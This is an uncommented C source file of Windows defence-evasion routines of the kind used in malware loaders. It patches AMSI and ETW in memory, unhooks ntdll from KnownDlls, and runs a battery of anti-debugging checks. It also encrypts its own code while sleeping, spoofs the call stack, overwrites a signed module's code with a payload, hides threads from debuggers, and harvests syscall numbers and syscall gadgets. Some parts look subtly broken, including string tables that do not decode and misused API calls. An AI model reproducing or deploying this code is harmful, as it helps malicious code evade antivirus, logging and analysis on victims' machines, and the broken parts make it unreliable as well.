#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <intrin.h>


static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static void* _get_amsi_module(void) {
    void* h = GetModuleHandleA("amsi.dll");
    if (!h) {
        h = LoadLibraryA("amsi.dll");
        if (!h) return 0;
    }
    return h;
}


static void* _get_ntdll_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void** ldr_ptr = (void**)((unsigned char*)peb + 0x18);
    void* ldr = *ldr_ptr;
    if (!ldr) return 0;

    void** list_ptr = (void**)((unsigned char*)ldr + 0x20);
    void* list_head = *list_ptr;
    void** entry = (void**)list_head;

    if (!entry || entry == (void**)list_head) return 0;
    entry = *(void***)entry;
    if (!entry || entry == (void**)list_head) return 0;

    return *(void**)((unsigned char*)entry + 0x20);
}


static void* _find_section(void* base, const char* name) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024 || e_lfanew < 64) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        int match = 1;
        for (int j = 0; j < 8; j++) {
            if (!name[j]) break;
            if (sec_hdr[i * 40 + j] != name[j]) {
                match = 0;
                break;
            }
        }
        if (match) return sec_hdr + (i * 40);
    }
    return 0;
}


static int _check_peb_flag(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    unsigned char being_debugged = *(unsigned char*)((unsigned char*)peb + 2);
    if (being_debugged) return 1;

    unsigned long nt_global_flag = *(unsigned long*)((unsigned char*)peb + 0x68);
    if (nt_global_flag & 0x70) return 1;

    return 0;
}

static int _check_heap_flags(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void* heap = *(void**)((unsigned char*)peb + 0x30);
    if (!heap) return 0;

    unsigned long flags = *(unsigned long*)((unsigned char*)heap + 0x14);
    unsigned long force_flags = *(unsigned long*)((unsigned char*)heap + 0x18);

    if ((flags & 0x40000000) || (force_flags & 0x40000000)) return 1;

    return 0;
}

static unsigned long long _rdtsc_diff(void) {
    unsigned long long t1 = __rdtsc();
    for (volatile int i = 0; i < 100; i++);
    unsigned long long t2 = __rdtsc();
    return t2 - t1;
}

static int _check_timing(void) {
    unsigned long long diff1 = _rdtsc_diff();
    unsigned long long diff2 = _rdtsc_diff();

    if (diff1 > 1000 || diff2 > 1000) return 1;

    return 0;
}


static unsigned long _get_image_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;
    return *(unsigned long*)((unsigned char*)peb + 0x10);
}

static unsigned char* _find_text_section(unsigned long base) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);
        char sec_name[9];
        for (int j = 0; j < 8; j++) sec_name[j] = current_sec[j];
        sec_name[8] = 0;

        if (sec_name[0] == '.' && sec_name[1] == 't' && sec_name[2] == 'e' && sec_name[3] == 'x' && sec_name[4] == 't') {
            unsigned long va = *(unsigned int*)(current_sec + 12);
            unsigned long size = *(unsigned int*)(current_sec + 8);
            return (unsigned char*)(base + va);
        }
    }

    return 0;
}

static unsigned long _get_text_size(unsigned long base) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);
        if (current_sec[0] == '.' && current_sec[1] == 't' && current_sec[2] == 'e' && current_sec[3] == 'x' && current_sec[4] == 't') {
            return *(unsigned int*)(current_sec + 8);
        }
    }

    return 0;
}

static void _xor_buffer(unsigned char* buffer, unsigned long size, unsigned long key) {
    for (unsigned long i = 0; i < size; i++) {
        buffer[i] ^= (unsigned char)((key >> (i % 4)) & 0xFF);
    }
}

static unsigned long _random_key(void) {
    unsigned long key = 0;
    __asm__ (
        "rdtsc\n\t"
        "movl %%eax, %0\n\t"
        : "=r" (key)
    );
    return key;
}


static void* _get_stack_ptr(void) {
    void* rsp = 0;
    __asm__ (
        "movq %%rsp, %0\n\t"
        : "=r" (rsp)
    );
    return rsp;
}

static void _set_rbp(void* rbp_val) {
    __asm__ (
        "movq %0, %%rbp\n\t"
        :
        : "r" (rbp_val)
    );
}

static void _push_value(void* val) {
    __asm__ (
        "pushq %0\n\t"
        :
        : "r" (val)
    );
}

static void _sub_rsp(unsigned long bytes) {
    __asm__ (
        "subq %0, %%rsp\n\t"
        :
        : "r" (bytes)
    );
}


static char _str_buffer[512];

static char* _decrypt_string(unsigned char* encrypted, unsigned char key, int len) {
    for (int i = 0; i < len; i++) {
        _str_buffer[i] = (char)(encrypted[i] ^ key);
    }
    _str_buffer[len] = 0;
    return _str_buffer;
}

static unsigned char _xor_key_gen(const char* original) {
    unsigned char key = 0x5A;
    for (int i = 0; original[i]; i++) {
        key = (key * 31 + original[i]) & 0xFF;
    }
    return key > 0 ? key : 0x5A;
}

static unsigned char* _encrypt_string_static(const char* str, unsigned char* key_out) {
    static unsigned char buffer[512];
    unsigned char key = _xor_key_gen(str);
    *key_out = key;

    for (int i = 0; str[i]; i++) {
        buffer[i] = (unsigned char)str[i] ^ key;
    }
    buffer[0] = 0;
    return buffer;
}


static void* _find_module_by_name(const char* dll_name) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void** ldr_ptr = (void**)((unsigned char*)peb + 0x18);
    void* ldr = *ldr_ptr;
    if (!ldr) return 0;

    void** list_ptr = (void**)((unsigned char*)ldr + 0x20);
    void* list_head = *list_ptr;
    void** entry = (void**)list_head;

    while (entry && entry != (void**)list_head) {
        void* base = *(void**)((unsigned char*)entry + 0x20);

        void** name_ptr = (void**)((unsigned char*)entry + 0x40);
        void* name_buf = *name_ptr;
        if (!name_buf) {
            entry = *(void***)entry;
            continue;
        }

        char cmp_name[256];
        unsigned char* src = (unsigned char*)name_buf;
        int i = 0;
        while (src[i] && i < 255) {
            cmp_name[i] = (char)src[i];
            i++;
        }
        cmp_name[i] = 0;

        char check_len = 0;
        while (dll_name[check_len]) check_len++;

        int match = 1;
        for (int j = 0; j <= check_len; j++) {
            if (cmp_name[j] != dll_name[j]) {
                match = 0;
                break;
            }
        }

        if (match) return base;

        entry = *(void***)entry;
    }

    return 0;
}

static unsigned char* _find_text_in_module(void* module_base, unsigned long* out_size) {
    unsigned char* base = (unsigned char*)module_base;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int nt_sig = *(unsigned int*)nt_hdr;
    if (nt_sig != 0x4550) return 0;

    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);
    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);

        if (current_sec[0] == '.' && current_sec[1] == 't' &&
            current_sec[2] == 'e' && current_sec[3] == 'x' &&
            current_sec[4] == 't') {

            unsigned long va = *(unsigned int*)(current_sec + 12);
            *out_size = *(unsigned int*)(current_sec + 8);
            return base + va;
        }
    }

    return 0;
}

static int _has_valid_signature(void* module_base) {
    unsigned char* base = (unsigned char*)module_base;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned char* nt_hdr = base + nt_offset;

    unsigned int cert_rva = *(unsigned int*)(nt_hdr + 0x98);
    return cert_rva != 0;
}


static int _get_current_thread_id(void) {
    int tid = 0;
    __asm__ (
        "call _get_tid\n\t"
        "jmp skip_tid\n\t"
        "_get_tid:\n\t"
        "movl %%fs:0x24, %%eax\n\t"
        "movl %%eax, %0\n\t"
        "ret\n\t"
        "skip_tid:\n\t"
        : "=r" (tid)
    );
    return tid;
}

typedef int (NTAPI *fn_set_thread_info)(void*, int, void*, unsigned long);

static fn_set_thread_info _get_ntset_thread_info(void) {
    void* ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return 0;

    return (fn_set_thread_info)GetProcAddress((HMODULE)ntdll, "NtSetInformationThread");
}

static void* _get_current_process(void) {
    return (void*)-1;
}

static void* _get_current_thread_handle(void) {
    void* handle = 0;
    typedef void* (NTAPI *fn_get_current)(void);
    fn_get_current get_current = (fn_get_current)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtCurrentThread");
    if (get_current) handle = get_current();
    if (!handle) handle = GetCurrentThread();
    return handle;
}


int _patch_amsi(void) {
    void* amsi_base = _get_amsi_module();
    if (!amsi_base) return 1;

    void* target = _resolve_export(amsi_base, 0x29FCD18EU);
    if (!target) return 0;

    unsigned long old_protect = 0;
    if (!VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    unsigned char* patch_ptr = (unsigned char*)target;
    patch_ptr[0] = 0xB8u;
    *(unsigned int*)(patch_ptr + 1) = 0x80070057u;
    patch_ptr[5] = 0xC3u;

    unsigned long tmp_protect = 0;
    VirtualProtect(target, 16, old_protect, &tmp_protect);

    void* ntdll = _get_ntdll_base();
    if (ntdll) {
        typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
        fn_flush flush_fn = (fn_flush)_resolve_export(ntdll, 0x80183ADFU);
        if (flush_fn) flush_fn((void*)-1, target, 16);
    }

    return 1;
}


int _patch_etw(void) {
    void* ntdll = _get_ntdll_base();
    if (!ntdll) return 0;

    void* target = _resolve_export(ntdll, 0x24A8D022U);
    if (!target) return 0;

    unsigned long old_protect = 0;
    if (!VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    unsigned char* patch_ptr = (unsigned char*)target;
    patch_ptr[0] = 0xB8u;
    *(unsigned int*)(patch_ptr + 1) = 0xC0000022u;
    patch_ptr[5] = 0xC3u;

    unsigned long tmp_protect = 0;
    VirtualProtect(target, 16, old_protect, &tmp_protect);

    typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
    fn_flush flush_fn = (fn_flush)_resolve_export(ntdll, 0x80183ADFU);
    if (flush_fn) flush_fn((void*)-1, target, 16);

    return 1;
}


int _unhook_ntdll(void) {
    void* ntdll = _get_ntdll_base();
    if (!ntdll) return 0;

    typedef int (NTAPI *fn_open)(void*, unsigned long, void*);
    typedef int (NTAPI *fn_map)(void*, void*, void**, unsigned long, unsigned long, void*, unsigned long, unsigned long, unsigned long, unsigned long);
    typedef int (NTAPI *fn_unmap)(void*, void*);
    typedef int (NTAPI *fn_close)(void*);

    fn_open open_fn = (fn_open)_resolve_export(ntdll, 0x17CFA34EU);
    fn_map map_fn = (fn_map)_resolve_export(ntdll, 0x231F196AU);
    fn_unmap unmap_fn = (fn_unmap)_resolve_export(ntdll, 0x595014ADU);
    fn_close close_fn = (fn_close)_resolve_export(ntdll, 0x8B8E133DU);

    if (!open_fn || !map_fn || !unmap_fn || !close_fn) return 0;

    wchar_t path[] = L"\\KnownDlls\\ntdll.dll";

    void* section = 0;
    if (!open_fn(&section, 0x00000020, 0)) return 0;

    void* clean_ntdll = 0;
    unsigned long view_size = 0;
    if (!map_fn(section, (void*)-1, &clean_ntdll, 0, 0, 0, &view_size, 0, 0, 0x02)) {
        close_fn(section);
        return 0;
    }

    void* text_sec = _find_section(ntdll, ".text");
    void* clean_sec = _find_section(clean_ntdll, ".text");

    if (!text_sec || !clean_sec) {
        unmap_fn((void*)-1, clean_ntdll);
        close_fn(section);
        return 0;
    }

    unsigned long text_size = *(unsigned int*)((unsigned char*)text_sec + 8);
    void* text_addr = (void*)((unsigned char*)ntdll + *(unsigned int*)((unsigned char*)text_sec + 12));
    void* clean_addr = (void*)((unsigned char*)clean_ntdll + *(unsigned int*)((unsigned char*)clean_sec + 12));

    unsigned long old_prot = 0;
    if (!VirtualProtect(text_addr, text_size, PAGE_EXECUTE_READWRITE, &old_prot)) {
        unmap_fn((void*)-1, clean_ntdll);
        close_fn(section);
        return 0;
    }

    CopyMemory(text_addr, clean_addr, text_size);

    unsigned long tmp_prot = 0;
    VirtualProtect(text_addr, text_size, old_prot, &tmp_prot);

    unmap_fn((void*)-1, clean_ntdll);
    close_fn(section);

    return 1;
}


int _check_debug(void) {
    if (_check_peb_flag()) return 1;
    if (_check_heap_flags()) return 1;
    if (_check_timing()) return 1;

    typedef int (WINAPI *fn_is_debugger_present)(void);
    fn_is_debugger_present is_present = (fn_is_debugger_present)GetProcAddress(GetModuleHandleA("kernel32.dll"), "IsDebuggerPresent");
    if (is_present && is_present()) return 1;

    typedef int (WINAPI *fn_check_remote)(void*, void*);
    fn_check_remote check_remote = (fn_check_remote)GetProcAddress(GetModuleHandleA("kernel32.dll"), "CheckRemoteDebuggerPresent");
    if (check_remote) {
        int result = 0;
        check_remote((void*)-1, &result);
        if (result) return 1;
    }

    typedef int (NTAPI *fn_query_info)(void*, int, void*, unsigned long, unsigned long*);
    fn_query_info query_info = (fn_query_info)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess");
    if (query_info) {
        void* debug_port = 0;
        unsigned long ret_len = 0;
        int status = query_info((void*)-1, 7, &debug_port, sizeof(debug_port), &ret_len);
        if (status >= 0 && debug_port) return 1;
    }

    return 0;
}


void _sleep_encrypted(unsigned long ms) {
    unsigned long base = _get_image_base();
    if (!base) return;

    unsigned char* text_ptr = _find_text_section(base);
    if (!text_ptr) return;

    unsigned long text_size = _get_text_size(base);
    if (!text_size) return;

    unsigned long xor_key = _random_key();

    _xor_buffer(text_ptr, text_size, xor_key);

    Sleep(ms);

    _xor_buffer(text_ptr, text_size, xor_key);
}


void _spoof_stack(void* return_addr) {
    #if defined(_WIN64)
    void* fake_rbp = 0;

    __asm__ (
        "subq $32, %%rsp\n\t"
        "movq %%rsp, %0\n\t"
        "movq %1, (%%rsp)\n\t"
        "movq %%rsp, %%rbp\n\t"
        : "=r" (fake_rbp)
        : "r" (return_addr)
        : "rsp", "rbp"
    );
    #else
    __asm__ (
        "subl $16, %%esp\n\t"
        "movl %%esp, %%ebp\n\t"
        "movl %0, (%%esp)\n\t"
        :
        : "r" (return_addr)
        : "esp", "ebp"
    );
    #endif
}

void _spoof_stack_nested(void* frame_ptr, void* return_addr) {
    #if defined(_WIN64)
    __asm__ (
        "pushq %1\n\t"
        "movq %%rsp, %%rbp\n\t"
        "movq %0, -8(%%rbp)\n\t"
        :
        : "r" (frame_ptr), "r" (return_addr)
        : "rbp", "rsp"
    );
    #else
    __asm__ (
        "pushl %1\n\t"
        "movl %%esp, %%ebp\n\t"
        "movl %0, -4(%%ebp)\n\t"
        :
        : "r" (frame_ptr), "r" (return_addr)
        : "ebp", "esp"
    );
    #endif
}


void _init_encrypted_strings(void) {
    unsigned char amsi_dll_key = 0x5A;
    unsigned char kernel32_dll_key = 0x5A;
    unsigned char ntdll_dll_key = 0x5A;
}

char* _get_amsi_dll_name(void) {
    static unsigned char enc[] = {0x0E, 0x1D, 0x0F, 0x01, 0x37, 0x06, 0x0B, 0x0B};
    return _decrypt_string(enc, 0x5A, 8);
}

char* _get_kernel32_name(void) {
    static unsigned char enc[] = {0x0F, 0x14, 0x1C, 0x0B, 0x14, 0x00, 0x33, 0x36, 0x00, 0x06, 0x0B, 0x0B};
    return _decrypt_string(enc, 0x5A, 12);
}

char* _get_ntdll_name(void) {
    static unsigned char enc[] = {0x0E, 0x17, 0x06, 0x0B, 0x0B};
    return _decrypt_string(enc, 0x5A, 5);
}

char* _get_is_debugger_present_name(void) {
    static unsigned char enc[] = {
        0x09, 0x0F, 0x1E, 0x06, 0x07, 0x1E, 0x0B, 0x1D, 0x06, 0x14, 0x1D, 0x01, 0x14, 0x00, 0x14, 0x1E, 0x17, 0x1A
    };
    return _decrypt_string(enc, 0x5A, 18);
}

char* _get_check_remote_debugger_name(void) {
    static unsigned char enc[] = {
        0x03, 0x08, 0x14, 0x1F, 0x0B, 0x0F, 0x1C, 0x14, 0x00, 0x14, 0x1E, 0x17, 0x1A, 0x06, 0x07, 0x1E, 0x0B, 0x1D, 0x06, 0x14, 0x1D, 0x01, 0x14, 0x00, 0x14, 0x1E, 0x17, 0x1A
    };
    return _decrypt_string(enc, 0x5A, 28);
}

char* _get_ntquery_info_process_name(void) {
    static unsigned char enc[] = {
        0x0E, 0x17, 0x1F, 0x1E, 0x14, 0x1A, 0x1E, 0x00, 0x09, 0x0E, 0x1C, 0x01, 0x06, 0x14, 0x01, 0x00, 0x09, 0x14, 0x1A, 0x06, 0x14, 0x1D, 0x0F, 0x1E
    };
    return _decrypt_string(enc, 0x5A, 24);
}

char* _get_ntflush_cache_name(void) {
    static unsigned char enc[] = {
        0x0E, 0x17, 0x1C, 0x0B, 0x1E, 0x0F, 0x08, 0x09, 0x0E, 0x1D, 0x0F, 0x1C, 0x1E, 0x07, 0x17, 0x01, 0x06, 0x08, 0x14, 0x1E
    };
    return _decrypt_string(enc, 0x5A, 20);
}


int _stomp_module(const char* target_dll, void* payload, unsigned long payload_size) {
    if (!target_dll || !payload || !payload_size) return 0;

    void* module_base = _find_module_by_name(target_dll);
    if (!module_base) return 0;

    if (!_has_valid_signature(module_base)) return 0;

    unsigned long text_size = 0;
    unsigned char* text_ptr = _find_text_in_module(module_base, &text_size);
    if (!text_ptr || !text_size) return 0;

    if (payload_size > text_size) return 0;

    DWORD old_protect = 0;
    if (!VirtualProtect(text_ptr, text_size, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    CopyMemory(text_ptr, payload, payload_size);

    DWORD tmp_protect = 0;
    VirtualProtect(text_ptr, text_size, old_protect, &tmp_protect);

    typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
    fn_flush flush_fn = (fn_flush)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtFlushInstructionCache");
    if (flush_fn) flush_fn((void*)-1, text_ptr, payload_size);

    return 1;
}


int _hide_current_thread(void) {
    fn_set_thread_info set_info = _get_ntset_thread_info();
    if (!set_info) return 0;

    void* thread_handle = _get_current_thread_handle();
    if (!thread_handle) return 0;

    int hide_flag = 1;
    int status = set_info(thread_handle, 0x11, &hide_flag, sizeof(hide_flag));

    if (status < 0) {
        int hide_flag_alt = 0x11;
        status = set_info(thread_handle, 0x11, &hide_flag_alt, 1);
    }

    return status >= 0 ? 1 : 0;
}

int _hide_all_threads(void) {
    typedef int (NTAPI *fn_get_threads)(void*, void*, unsigned long, unsigned long*);
    fn_get_threads get_threads = (fn_get_threads)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtGetNextThread");

    if (!get_threads) {
        _hide_current_thread();
        return 1;
    }

    void* process = _get_current_process();
    void* thread = 0;

    while (1) {
        void* next_thread = 0;
        int status = get_threads(process, thread, 0, &next_thread);

        if (status < 0 || !next_thread) break;

        fn_set_thread_info set_info = _get_ntset_thread_info();
        if (set_info) {
            int hide_flag = 1;
            set_info(next_thread, 0x11, &hide_flag, sizeof(hide_flag));
        }

        if (thread) {
            typedef int (NTAPI *fn_close)(void*);
            fn_close close_fn = (fn_close)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtClose");
            if (close_fn) close_fn(thread);
        }

        thread = next_thread;
    }

    if (thread) {
        typedef int (NTAPI *fn_close)(void*);
        fn_close close_fn = (fn_close)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtClose");
        if (close_fn) close_fn(thread);
    }

    return 1;
}

int _unhide_threads(void) {
    fn_set_thread_info set_info = _get_ntset_thread_info();
    if (!set_info) return 0;

    void* thread = _get_current_thread_handle();
    if (!thread) return 0;

    int unhide_flag = 0;
    int status = set_info(thread, 0x11, &unhide_flag, sizeof(unhide_flag));

    return status >= 0 ? 1 : 0;
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned char ssn_byte = func_addr[4];
            unsigned char check_byte = func_addr[5];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[6] == 0xC3)) {
                *ssn = (unsigned short)ssn_byte;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}
